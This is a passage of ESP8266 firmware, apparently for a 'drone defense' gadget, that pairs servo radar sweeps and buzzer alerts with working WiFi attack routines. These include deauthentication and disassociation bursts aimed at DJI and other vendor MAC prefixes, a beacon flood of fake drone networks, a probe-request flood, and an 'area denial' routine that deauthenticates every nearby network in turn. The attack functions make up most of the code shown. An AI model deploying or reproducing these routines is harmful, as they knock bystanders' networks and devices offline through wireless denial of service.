            {0x60, 0x60, 0x1F},  // DJI
            {0x34, 0xD2, 0x62},  // DJI Mavic
        };

        for (int oui = 0; oui < 7; oui++) {
            // Set destination to specific OUI with random last 3 bytes
            deauthPacket[4] = commonOUIs[oui][0];
            deauthPacket[5] = commonOUIs[oui][1];
            deauthPacket[6] = commonOUIs[oui][2];
            deauthPacket[7] = random(256);
            deauthPacket[8] = random(256);
            deauthPacket[9] = random(256);

            for (int i = 0; i < 5; i++) {
                wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
                delayMicroseconds(300);
            }
        }

        // Reset destination to broadcast for next cycle
        memset(&deauthPacket[4], 0xFF, 6);
    }
}

// ============================================================================
// BEACON FLOOD ATTACK - ENHANCED
// Creates fake WiFi networks that look like real drone networks
// ============================================================================
void performBeaconFlood() {
    static int channelRotation = 0;
    static uint8_t fakeMacs[BEACON_SSID_COUNT][6];
    static bool macsGenerated = false;

    // Generate persistent MACs (so networks appear stable)
    if (!macsGenerated) {
        for (int i = 0; i < BEACON_SSID_COUNT; i++) {
            // Use DJI-like OUIs for some
            if (i < 5) {
                fakeMacs[i][0] = 0x60;
                fakeMacs[i][1] = 0x60;
                fakeMacs[i][2] = 0x1F;
            } else if (i < 10) {
                fakeMacs[i][0] = 0xCC;
                fakeMacs[i][1] = 0xFA;
                fakeMacs[i][2] = 0x00;
            } else {
                fakeMacs[i][0] = random(256) | 0x02;  // Local bit set
                fakeMacs[i][1] = random(256);
                fakeMacs[i][2] = random(256);
            }
            fakeMacs[i][3] = random(256);
            fakeMacs[i][4] = random(256);
            fakeMacs[i][5] = random(256);
        }
        macsGenerated = true;
    }

    // Channel hopping for wider coverage
    if (beaconChannel == 0) {
        channelRotation = (channelRotation % 3);
        int channels[] = {1, 6, 11};
        wifi_set_channel(channels[channelRotation]);
        channelRotation++;
    } else {
        wifi_set_channel(beaconChannel);
    }

    for (int i = 0; i < BEACON_SSID_COUNT; i++) {
        // Set MAC address
        memcpy(&beaconPacket[10], fakeMacs[i], 6);
        memcpy(&beaconPacket[16], fakeMacs[i], 6);

        // Set SSID
        String ssid = beaconSSIDs[i];
        int ssidLen = min((int)ssid.length(), 32);
        beaconPacket[37] = ssidLen;

        memset(&beaconPacket[38], 0, 32);
        memcpy(&beaconPacket[38], ssid.c_str(), ssidLen);

        // Set channel
        beaconPacket[82] = wifi_get_channel();

        // Increment sequence for each beacon
        static uint16_t beaconSeq = 0;
        beaconSeq++;
        beaconPacket[22] = beaconSeq & 0xFF;
        beaconPacket[23] = (beaconSeq >> 8) & 0x0F;

        // Send multiple beacons per SSID for reliability
        for (int j = 0; j < 3; j++) {
            wifi_send_pkt_freedom(beaconPacket, sizeof(beaconPacket), 0);
            delayMicroseconds(500);
        }
    }
}

// ============================================================================
// PROBE REQUEST FLOOD - ENHANCED
// Floods network with probe requests to overwhelm APs
// ============================================================================
void performProbeFlood() {
    static int currentProbeChannel = 1;
    static uint16_t probeSeq = 0;

    // Rapid channel hopping for maximum coverage
    if (beaconChannel == 0) {
        currentProbeChannel++;
        if (currentProbeChannel > 13) currentProbeChannel = 1;
        wifi_set_channel(currentProbeChannel);
    } else {
        wifi_set_channel(beaconChannel);
    }

    // Use common device OUIs to look legitimate
    uint8_t probeOUIs[][3] = {
        {0xAC, 0xBC, 0x32},  // Apple
        {0x8C, 0x85, 0x90},  // Apple
        {0x54, 0x4E, 0x90},  // Samsung
        {0x00, 0x1A, 0x2B},  // Generic
        {0xCC, 0xFA, 0x00},  // DJI
    };

    // Burst of probe requests
    for (int i = 0; i < 100; i++) {
        // Use rotating OUIs
        int ouiIdx = i % 5;
        probePacket[10] = probeOUIs[ouiIdx][0];
        probePacket[11] = probeOUIs[ouiIdx][1];
        probePacket[12] = probeOUIs[ouiIdx][2];
        probePacket[13] = random(256);
        probePacket[14] = random(256);
        probePacket[15] = random(256);

        // Update sequence
        probeSeq++;
        probePacket[22] = probeSeq & 0xFF;
        probePacket[23] = (probeSeq >> 8) & 0x0F;

        wifi_send_pkt_freedom(probePacket, sizeof(probePacket), 0);
        delayMicroseconds(200);
    }
}

// ============================================================================
// DEAUTH ALL NETWORKS - AREA DENIAL
// Rapidly cycles through all networks with multi-frame attacks
// ============================================================================
void performDeauthAll() {
    if (networkCount == 0) return;

    static int currentTarget = 0;
    static unsigned long lastChannelHop = 0;

    // Rapid target rotation
    currentTarget = (currentTarget + 1) % networkCount;

    // Parse BSSID of current target
    uint8_t bssid[6];
    int values[6];

    if (sscanf(networks[currentTarget].bssid.c_str(), "%x:%x:%x:%x:%x:%x",
               &values[0], &values[1], &values[2],
               &values[3], &values[4], &values[5]) == 6) {

        for (int i = 0; i < 6; i++) {
            bssid[i] = (uint8_t) values[i];
        }

        // Switch to target channel
        wifi_set_channel(networks[currentTarget].channel);

        // Set targets in packets
        memcpy(&deauthPacket[10], bssid, 6);
        memcpy(&deauthPacket[16], bssid, 6);
        memcpy(&disassocPacket[10], bssid, 6);
        memcpy(&disassocPacket[16], bssid, 6);

        // Burst of deauth + disassoc frames
        for (int i = 0; i < 15; i++) {
            // Deauth broadcast
            deauthPacket[24] = reasonCodes[i % 6];
            deauthPacket[22] = (currentTarget * 100 + i) & 0xFF;
            wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);

            // Disassoc broadcast
            disassocPacket[24] = reasonCodes[(i + 1) % 6];
            disassocPacket[22] = (currentTarget * 100 + i + 50) & 0xFF;
            wifi_send_pkt_freedom(disassocPacket, sizeof(disassocPacket), 0);

            delayMicroseconds(200);
        }

        // Prioritize drone networks - extra attacks
        if (networks[currentTarget].isDrone) {
            for (int i = 0; i < 30; i++) {
                deauthPacket[22] = (currentTarget * 100 + i + 100) & 0xFF;
                wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
                delayMicroseconds(100);
            }
        }

        // Reset destination to broadcast
        memset(&deauthPacket[4], 0xFF, 6);
        memset(&disassocPacket[4], 0xFF, 6);
    }
}

// ============================================================================
// LCD UPDATE (disabled - no LCD connected)
// ============================================================================
void updateLCD() {
    // LCD removed - using web dashboard only
}

// ============================================================================
// ALERT HANDLING - SPEAKER/BUZZER
// ============================================================================
void handleAlerts() {
    if (!systemArmed) {
        digitalWrite(LED_ALERT_PIN, LOW);
        noTone(BUZZER_PIN);
        return;
    }

    switch (alertLevel) {
        case 0:
            // All clear
            digitalWrite(LED_ALERT_PIN, LOW);
            noTone(BUZZER_PIN);
            break;
        case 1:
            // Low alert - slow blink, single beep
            digitalWrite(LED_ALERT_PIN, (millis() / 1000) % 2);
            if ((millis() / 2000) % 2 == 0 && (millis() % 2000) < 100) {
                tone(BUZZER_PIN, 1000, 100);  // 1kHz short beep
            }
            break;
        case 2:
            // Medium alert - fast blink, warning tone
            digitalWrite(LED_ALERT_PIN, (millis() / 250) % 2);
            if ((millis() / 500) % 2 == 0) {
                tone(BUZZER_PIN, 2000);  // 2kHz warning
            } else {
                noTone(BUZZER_PIN);
            }
            break;
        case 3:
            // CRITICAL - solid LED, loud siren
            digitalWrite(LED_ALERT_PIN, HIGH);
            // Siren effect - alternating frequencies
            if ((millis() / 150) % 2 == 0) {
                tone(BUZZER_PIN, 3000);  // High tone
            } else {
                tone(BUZZER_PIN, 2000);  // Low tone
            }
            break;
    }
}

// Attack alert sound
void playAttackAlert() {
    // Triple beep for attack start
    for (int i = 0; i < 3; i++) {
        tone(BUZZER_PIN, 2500, 100);
        delay(150);
    }
}

// Proximity alert based on distance
void checkProximityAlert(int distance) {
    if (!systemArmed) return;

    if (distance <= CRITICAL_DISTANCE && distance > 0) {
        // CRITICAL - very close object!
        alertLevel = 3;
    } else if (distance <= WARNING_DISTANCE) {
        // WARNING
        alertLevel = max(alertLevel, 2);
    } else if (distance <= DETECTION_THRESHOLD) {
        // Detection
        alertLevel = max(alertLevel, 1);
    }
}

// ============================================================================
// STARTUP SWEEP
// ============================================================================
void startupSweep() {
    Serial.println("Performing startup sweep...");

    // Play startup sound
    playStartupSound();

    // Sweep from min to max
    for (int angle = radarMinAngle; angle <= radarMaxAngle; angle += 5) {
        radarServo.write(angle);
        delay(15);
        yield();
    }

    // Sweep back to start
    for (int angle = radarMaxAngle; angle >= radarMinAngle; angle -= 5) {
        radarServo.write(angle);
        delay(15);
        yield();
    }

    // Set to start position
    currentAngle = radarMinAngle;
    sweepDirection = 1;
    radarServo.write(currentAngle);
    delay(100);

    // Ready beep
    tone(BUZZER_PIN, 2000, 200);
    delay(250);
    tone(BUZZER_PIN, 2500, 200);

    Serial.println("Startup sweep complete - radar ready");
}

// Startup sound - ascending tones
void playStartupSound() {
    tone(BUZZER_PIN, 500, 100);
    delay(120);
    tone(BUZZER_PIN, 750, 100);
    delay(120);
    tone(BUZZER_PIN, 1000, 100);
    delay(120);
    tone(BUZZER_PIN, 1500, 150);
    delay(200);
}

// ============================================================================
// DATA TRANSMISSION TO SERVER
// ============================================================================
void sendDataToServer() {
    // This function sends data to the laptop server via HTTP
    // The server will handle the dashboard updates

    // Data is already exposed via HTTP endpoints
    // The laptop server polls these endpoints
}

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================
extern "C" {
    #include "user_interface.h"
    int wifi_send_pkt_freedom(uint8_t *buf, int len, bool sys_seq);
}
